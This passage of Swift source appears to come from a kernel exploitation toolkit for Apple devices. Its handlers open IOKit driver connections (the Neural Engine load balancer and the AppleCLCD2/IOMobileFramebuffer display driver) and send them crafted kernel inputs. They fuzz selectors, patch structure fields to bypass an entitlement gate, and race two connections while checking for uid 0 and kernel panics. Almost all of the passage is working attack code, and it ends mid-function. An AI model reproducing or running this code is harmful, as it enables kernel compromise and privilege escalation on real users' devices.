    ///            [fill=HEX] [d=off:hex[:W],..] [p=off:hex[:W],..]
    ///            [sc=v,..] [so=N] [sos=HEX]
    ///
    /// Allocates a page-aligned descriptor (0xd88 by default) and param block
    /// (0xe8 by default) in this process, patches their user VAs into the
    /// 0x20-byte structure input, and calls the selector synchronously.
    /// The kernel maps the two blobs directly from these user addresses, so
    /// their contents are fully ours to craft.
    private func cmdANEPDesc(args: [String]) -> String {
        var service = "H1xANELoadBalancer"
        var sel: UInt32 = 2
        var want: UInt32 = 4
        var dlen = 0xd88
        var plen = 0xe8
        var soc = 0
        var sos = 0
        var fillDesc = 0
        var dVAOverride: UInt64? = nil
        var pVAOverride: UInt64? = nil
        var scVals: [UInt64] = []
        var dsets: [(Int, UInt64, Int)] = []
        var psets: [(Int, UInt64, Int)] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "sel": sel = UInt32(v) ?? sel
                case "type": want = UInt32(v) ?? want
                case "dlen": dlen = Int(v, radix: 16) ?? Int(v) ?? dlen
                case "plen": plen = Int(v, radix: 16) ?? Int(v) ?? plen
                case "so": soc = Int(v) ?? soc
                case "sos": sos = Int(v, radix: 16) ?? Int(v) ?? sos
                case "fill": fillDesc = Int(v, radix: 16) ?? 0
                case "dva": dVAOverride = UInt64(v, radix: 16)
                case "pva": pVAOverride = UInt64(v, radix: 16)
                case "sc": scVals = v.split(separator: ",").map { UInt64($0, radix: 16) ?? 0 }
                case "d":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            dsets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                case "p":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            psets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                default: break
                }
            } else if !a.hasPrefix("-") {
                service = a
            }
        }
        if dlen < 0x20 { dlen = 0x20 }
        if plen < 0x20 { plen = 0x20 }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anepdesc: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCall = dlsym(kit, "IOConnectCallMethod") else {
            return "anepdesc: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CallFn = @convention(c) (UInt32, UInt32,
                                           UnsafePointer<UInt64>?, UInt32,
                                           UnsafeRawPointer?, Int,
                                           UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                           UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCall, to: CallFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "anepdesc: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anepdesc: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anepdesc: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        // Page-aligned so the kernel's alignment check on the descriptor
        // address passes. Keep the mapping at least one page.
        let cap = max(dlen, 0x1000)
        let pcap = max(plen, 0x1000)
        let desc = UnsafeMutableRawPointer.allocate(byteCount: cap, alignment: 0x1000)
        let param = UnsafeMutableRawPointer.allocate(byteCount: pcap, alignment: 0x1000)
        defer { desc.deallocate(); param.deallocate() }
        memset(desc, Int32(fillDesc & 0xff), cap)
        memset(param, Int32(fillDesc & 0xff), pcap)
        let db = desc.assumingMemoryBound(to: UInt8.self)
        let pb = param.assumingMemoryBound(to: UInt8.self)
        for (off, val, wdt) in dsets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < dlen {
                db[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }
        for (off, val, wdt) in psets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < plen {
                pb[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }

        // The kernel-side handler (ANE_DoProgramCreate) reads structureInput
        // as a 2-element {userVA, size} descriptor array and rejects anything
        // whose sizes are not exactly 0xd88 / 0xe8:
        //   [0x00] desc VA   [0x08] 0xd88
        //   [0x10] param VA  [0x18] 0xe8
        var si = [UInt8](repeating: 0, count: 0x20)
        let dAddr = dVAOverride ?? UInt64(UInt(bitPattern: desc))
        let pAddr = pVAOverride ?? UInt64(UInt(bitPattern: param))
        for i in 0..<8 {
            si[i] = UInt8((dAddr >> (8 * UInt64(i))) & 0xff)
            si[0x10 + i] = UInt8((pAddr >> (8 * UInt64(i))) & 0xff)
        }
        let dSz = UInt64(dlen)
        let pSz = UInt64(plen)
        for i in 0..<8 {
            si[0x08 + i] = UInt8((dSz >> (8 * UInt64(i))) & 0xff)
            si[0x18 + i] = UInt8((pSz >> (8 * UInt64(i))) & 0xff)
        }

        var scalars = scVals
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var soCnt: UInt32 = UInt32(soc)
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var sosCnt = sos
        let kr: Int32 = scalars.withUnsafeBufferPointer { sp in
            si.withUnsafeBytes { sb in
                out.withUnsafeMutableBufferPointer { ob in
                    sOut.withUnsafeMutableBytes { sto in
                        call(conn, sel, sp.baseAddress, UInt32(scalars.count),
                             sb.baseAddress, sb.count,
                             ob.baseAddress, &soCnt,
                             sto.baseAddress, &sosCnt)
                    }
                }
            }
        }
        var lines = [String(format: "anepdesc: %@ sel %d type %d dlen=%#x plen=%#x desc=%#llx param=%#llx uid=%d",
                            service, sel, want, dlen, plen, dAddr, pAddr, getuid())]
        lines.append(String(format: "  call -> 0x%08x  scalars=%d",
                            UInt32(bitPattern: kr), scalars.count))
        lines.append("  scalarOutCnt=\(soCnt) structOutCnt=\(sosCnt)")
        lines.append("  si=" + si.map { String(format: "%02x", $0) }.joined())
        if soc > 0 {
            lines.append("  scalarOut=[" + out.map { String(format: "%#llx", $0) }.joined(separator: ",") + "]")
        }
        if sos > 0 {
            let nz = sOut.enumerated().filter { $0.element != 0 }
            lines.append("  structOut nonzero=\(nz.count)" + (nz.isEmpty ? "" :
                " first: " + nz.prefix(16).map { String(format: "+%#x=%02x", $0.offset, $0.element) }.joined(separator: " ")))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// IMF dispatch @ 0x8032560 on 24A446 KC — pins from lab/kc/imf_selector_map.py [O].
    private func cmdIMFFuzz(args: [String]) -> String {
        let name = args.first ?? "IOMobileFramebuffer"
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 3, 0, 0, 0), (1, 0, 0, 0, 0), (2, 0, 0, 0, 0), (3, 2, 0, 1, 0),
            (4, 0, 0, 1, 0), (5, 0, 0x6e0, 0, 0), (6, 3, 0, 0, 0), (7, 0, 0, 1, 0),
            (8, 0, 0, 2, 0), (9, 2, 0, 0, 0), (10, 1, 0, 0, 0), (11, 2, 0, 0, 0),
            (12, 1, 0, 0, 0), (13, 1, 0, 0, 0), (14, 2, 0, 1, 0), (15, 2, 0, 1, 0),
            (16, 1, 0, 0, 0), (17, 0, 0xc0c, 0, 0), (18, 0, 0, 1, 0), (19, 1, 0, 0, 0),
            (20, 2, 0, 0, 0), (21, 2, 0, 0, 0), (22, 1, 0, 0, 0), (23, 2, 0, 0, 0),
            (24, 0, 0, 0, 0x10), (25, 0, 0, 1, 0), (26, 0, 0, 0, 0), (27, 0, 0, 0, 0xc0c),
            (28, 0, 0, 1, 0), (29, 0, 0, 0, 8), (30, 1, 0, 0, 0), (31, 1, 0, 0, 0),
            (32, 2, 0, 0, 0), (33, 1, 0, 0, 0), (34, 1, 0, 0, 0), (35, 1, 0, 0, 0),
        ]
        return ioExactMethodProbe(service: name, label: "imffuzz", probes: probes)
    }

    private func cmdIMFBringup(args: [String]) -> String {
        // Census: IOMobileFramebuffer name often fails; display chain is AppleCLCD2 [O].
        let name = args.first ?? "AppleCLCD2"
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfbringup: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfbringup: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(name) else { return "imfbringup: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "imfbringup: service missing\n" }
        var conn: UInt32 = 0
        var openType: UInt32 = 0
        var opened = false
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { openType = t; opened = true; break }
        }
        if !opened { return "imfbringup: cannot open \(name)\n" }
        defer { _ = ioClose(conn) }

        func imfCall(sel: UInt32, si: UInt32, st: Int, soc: UInt32, sos: Int,
                     inScalars: [UInt64] = []) -> (Int32, [UInt64]) {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            for (i, v) in inScalars.prefix(Int(si)).enumerated() { input[i] = v }
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt: UInt32 = soc
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, sel, input, si,
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            return (kr, out)
        }

        var lines = ["imfbringup: \(name) type \(openType) uid=\(getuid())"]
        let steps: [(UInt32, UInt32, Int, UInt32, Int, [UInt64])] = [
            (4, 0, 0, 1, 0, []), (7, 0, 0, 1, 0, []), (8, 0, 0, 2, 0, []),
        ]
        var token: UInt64 = 0
        var dispW: UInt32 = 0
        var dispH: UInt32 = 0
        for (sel, si, st, soc, sos, scalars) in steps {
            let (kr, out) = imfCall(sel: sel, si: si, st: st, soc: soc, sos: sos, inScalars: scalars)
            if sel == 4, out.first != nil { token = out[0] }
            if sel == 8, out.count >= 2 {
                dispW = UInt32(truncatingIfNeeded: out[0])
                dispH = UInt32(truncatingIfNeeded: out[1])
            }
            lines.append(String(format: "  sel %-2d -> 0x%08x out=%#x,%#x",
                                sel, UInt32(bitPattern: kr), out.first ?? 0, out.count > 1 ? out[1] : 0))
        }
        func imfSel5Fill(_ variant: Int) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            func putU32(_ off: Int, _ v: UInt32) {
                guard off + 4 <= s.count else { return }
                s[off] = UInt8(v & 0xff); s[off + 1] = UInt8((v >> 8) & 0xff)
                s[off + 2] = UInt8((v >> 16) & 0xff); s[off + 3] = UInt8((v >> 24) & 0xff)
            }
            func putU64(_ off: Int, _ v: UInt64) {
                for i in 0..<8 { s[off + i] = UInt8((v >> (8 * i)) & 0xff) }
            }
            putU64(0, token)
            putU32(8, dispW)
            putU32(12, dispH)
            putU32(0x98, UInt32(truncatingIfNeeded: token)) // [O] shim+0x5a0 reads w1 @ struct+0x98
            s[0x351] = 0 // [O] tbz at 0x8ebecb8: bit clear → main CLCD path @ 0xebed1c
            if variant >= 1 { putU32(0, UInt32(truncatingIfNeeded: token)) }
            if variant >= 2 {
                s[0x3f2] = 0 // clear gain-map entitlement gate (client @ 0x9ac9278)
            }
            if variant >= 3 {
                // Sub-structs referenced at +0x9c/+0xac/+0x10c/+0x432 [O] 0x8ebeda8..
                for off in [0x9c, 0xac, 0x10c, 0x432, 0x442] { putU32(off, 0) }
            }
            return s
        }
        func probeSel5(_ label: String, chaseSel15: Bool = false) {
            for v in 0...4 {
                var sIn = imfSel5Fill(v)
                if v == 4 { sIn[0x351] = 1 } // [O] opposite branch @ 0x8ebecb8
                var out = [UInt64](repeating: 0, count: 1)
                var soCnt: UInt32 = 0
                var stoCnt = 0
                var emptyIn = [UInt64]()
                let kr = sIn.withUnsafeBytes { src -> Int32 in
                    call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
                }
                lines.append(String(format: "  sel 5 %@ v%d -> 0x%08x", label, v, UInt32(bitPattern: kr)))
                if chaseSel15 && kr == 0 {
                    let (k15, o15) = imfCall(sel: 15, si: 2, st: 0, soc: 1, sos: 0,
                                               inScalars: [token, 0])
                    lines.append(String(format: "    → immediate sel15 -> 0x%08x out=%#x",
                                        UInt32(bitPattern: k15), o15.first ?? 0))
                }
            }
        }
        lines.append("  --- sel 5 before provider setup ---")
        probeSel5("pre", chaseSel15: true)
        let tailSteps: [(UInt32, UInt32, Int, UInt32, Int, [UInt64])] = [
            (18, 0, 0, 1, 0, []), (25, 0, 0, 1, 0, []),
            (16, 1, 0, 0, 0, [1]), (19, 1, 0, 0, 0, [1]),
            (24, 0, 0, 0, 0x10, []), (27, 0, 0, 0, 0xc0c, []),
            (17, 0, 0xc0c, 0, 0, []),
        ]
        for (sel, si, st, soc, sos, scalars) in tailSteps {
            let (kr, out) = imfCall(sel: sel, si: si, st: st, soc: soc, sos: sos, inScalars: scalars)
            lines.append(String(format: "  sel %-2d -> 0x%08x out=%#x,%#x",
                                sel, UInt32(bitPattern: kr), out.first ?? 0, out.count > 1 ? out[1] : 0))
        }
        lines.append("  --- sel 5 after provider setup ---")
        probeSel5("post")
        for pair in [(token, UInt64(0)), (0, 0), (1, 0)] as [(UInt64, UInt64)] {
            let (kr, out) = imfCall(sel: 15, si: 2, st: 0, soc: 1, sos: 0, inScalars: [pair.0, pair.1])
            lines.append(String(format: "  sel 15 w0=%#x w1=%#x -> 0x%08x out=%#x",
                                pair.0, pair.1, UInt32(bitPattern: kr), out.first ?? 0))
        }
        let (kr20, _) = imfCall(sel: 20, si: 2, st: 0, soc: 0, sos: 0, inScalars: [token, 0])
        lines.append(String(format: "  sel 20 -> 0x%08x", UInt32(bitPattern: kr20)))
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Lightweight IMF race: two connections, interleaved sel 15/20 with table-exact shapes.
    private func cmdIMFRace(args: [String]) -> String {
        let iters = max(Int(args.first ?? "200") ?? 200, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }
        guard let c1 = openConn(), let c2 = openConn() else {
            return "imfrace: cannot open two \(name) connections\n"
        }
        defer { _ = ioClose(c1); _ = ioClose(c2) }

        func imfQuickSetup(_ conn: UInt32) -> UInt64 {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 { w = UInt32(truncatingIfNeeded: wh[0]); h = UInt32(truncatingIfNeeded: wh[1]) }
            var s5 = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s5[i] = UInt8((token >> (8 * i)) & 0xff) }
            s5[8] = UInt8(w & 0xff); s5[9] = UInt8((w >> 8) & 0xff)
            s5[12] = UInt8(h & 0xff); s5[13] = UInt8((h >> 8) & 0xff)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            _ = s5.withUnsafeBytes { src in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            _ = step(18, 0, 0, 1, 0)
            _ = step(25, 0, 0, 1, 0)
            return token
        }
        let tok1 = imfQuickSetup(c1)
        let tok2 = imfQuickSetup(c2)

        var ok15 = 0, ok20 = 0, err = 0, lastKr: UInt32 = 0
        let sel15: (UInt32, UInt64) -> Int32 = { conn, tok in
            var input: [UInt64] = [tok, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }
        let sel20: (UInt32, UInt64) -> Int32 = { conn, tok in
            var input: [UInt64] = [tok, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            return call(conn, 20, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }
        for _ in 0..<iters {
            let a = sel15(c1, tok1); let b = sel20(c2, tok2)
            let c = sel15(c2, tok2); let d = sel20(c1, tok1)
            if UInt32(bitPattern: a) == 0 { ok15 += 1 } else { err += 1; lastKr = UInt32(bitPattern: a) }
            if UInt32(bitPattern: c) == 0 { ok15 += 1 } else { err += 1; lastKr = UInt32(bitPattern: c) }
            if UInt32(bitPattern: b) == 0 { ok20 += 1 } else if UInt32(bitPattern: b) != 0xe00002bc {
                err += 1; lastKr = UInt32(bitPattern: b)
            }
            if UInt32(bitPattern: d) == 0 { ok20 += 1 } else if UInt32(bitPattern: d) != 0xe00002bc {
                err += 1; lastKr = UInt32(bitPattern: d)
            }
        }
        return String(format: """
            imfrace: %d iters, tok1=%#x tok2=%#x, sel15/20 interleave
              sel15 success (kr=0): %d
              sel20 success (kr=0): %d
              other errors: %d (last=0x%08x)
              uid=%d — survived (no panic this window)
            """, iters, tok1, tok2, ok15, ok20, err, lastKr, getuid())
    }

    /// 112459-focused race: never poison sel 5 with variants 1–4 or post-tail calls.
    /// Each round reopens two connections, runs 4/7/8 + one sel 5 (v0 fill), then interleaved sel 15.
    private func cmdIMFRace5(args: [String]) -> String {
        let iters = max(Int(args.first ?? "500") ?? 500, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        let bursts = max(Int(args.count > 2 ? args[2] : "4") ?? 4, 1)
        let deadline = Date().addingTimeInterval(min(Double(args.count > 3 ? Int(args[3]) ?? 90 : 90), 600))

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace5: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace5: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }

        func fillSel5V0(token: UInt64, w: UInt32, h: UInt32) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s[i] = UInt8((token >> (8 * i)) & 0xff) }
            s[8] = UInt8(w & 0xff); s[9] = UInt8((w >> 8) & 0xff)
            s[10] = UInt8((w >> 16) & 0xff); s[11] = UInt8((w >> 24) & 0xff)
            s[12] = UInt8(h & 0xff); s[13] = UInt8((h >> 8) & 0xff)
            s[14] = UInt8((h >> 16) & 0xff); s[15] = UInt8((h >> 24) & 0xff)
            let tok32 = UInt32(truncatingIfNeeded: token)
            s[0x98] = UInt8(tok32 & 0xff); s[0x99] = UInt8((tok32 >> 8) & 0xff)
            s[0x9a] = UInt8((tok32 >> 16) & 0xff); s[0x9b] = UInt8((tok32 >> 24) & 0xff)
            s[0x351] = 0
            return s
        }

        /// 4→7→8→sel5 v0 once. Returns (token, sel5 kr).
        func minimal478Sel5(_ conn: UInt32) -> (UInt64, Int32) {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 {
                w = UInt32(truncatingIfNeeded: wh[0])
                h = UInt32(truncatingIfNeeded: wh[1])
            }
            let s5 = fillSel5V0(token: token, w: w, h: h)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            let kr = s5.withUnsafeBytes { src -> Int32 in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            return (token, kr)
        }

        func sel15(_ conn: UInt32, _ token: UInt64) -> Int32 {
            var input: [UInt64] = [token, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        var rounds = 0
        var sel5ok = 0, sel5fail = 0
        var sel15ok = 0
        var krHist: [UInt32: Int] = [:]
        var firstSel15OkRound: Int?

        while rounds < iters && Date() < deadline {
            guard let c1 = openConn(), let c2 = openConn() else {
                return "imfrace5: cannot open two \(name) connections (round \(rounds))\n"
            }
            let (tok1, k5a) = minimal478Sel5(c1)
            let (tok2, k5b) = minimal478Sel5(c2)
            if k5a == 0 { sel5ok += 1 } else { sel5fail += 1 }
            if k5b == 0 { sel5ok += 1 } else { sel5fail += 1 }

            for _ in 0..<bursts {
                for (c, tok, k5) in [(c1, tok1, k5a), (c2, tok2, k5b)] where k5 == 0 {
                    let kr = sel15(c, tok)
                    let u = UInt32(bitPattern: kr)
                    krHist[u, default: 0] += 1
                    if kr == 0 {
                        sel15ok += 1
                        if firstSel15OkRound == nil { firstSel15OkRound = rounds }
                    }
                }
            }
            _ = ioClose(c1)
            _ = ioClose(c2)
            rounds += 1
        }

        let hist = krHist.sorted { $0.key < $1.key }
            .map { String(format: "0x%08x=%d", $0.key, $0.value) }
            .joined(separator: " ")
        var lines = [
            "imfrace5: \(rounds) round(s), \(name), bursts/round=\(bursts)",
            "  sel5 ok/fail: \(sel5ok)/\(sel5fail)",
            "  sel15 ok: \(sel15ok)",
            "  sel15 kr histogram: \(hist.isEmpty ? "(none)" : hist)",
        ]
        if let r = firstSel15OkRound {
            lines.append("  first sel15 success at round \(r)")
        }
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        lines.append("  uid=\(getuid()) — survived (no panic this window)")
        return lines.joined(separator: "\n") + "\n"
    }

    /// imfrace5 + table-exact bridge selectors (20/6/12) after sel5=0, then sel15.
    /// Optional 5th arg: profile `all` (default), `12`, `tail12`, `tail20`, `tail1912`, …
    private func cmdIMFRace5b(args: [String]) -> String {
        let iters = max(Int(args.first ?? "500") ?? 500, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        let bursts = max(Int(args.count > 2 ? args[2] : "4") ?? 4, 1)
        let deadline = Date().addingTimeInterval(min(Double(args.count > 3 ? Int(args[3]) ?? 90 : 90), 600))
        let profile = args.count > 4 ? args[4].lowercased() : "all"

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace5b: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace5b: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
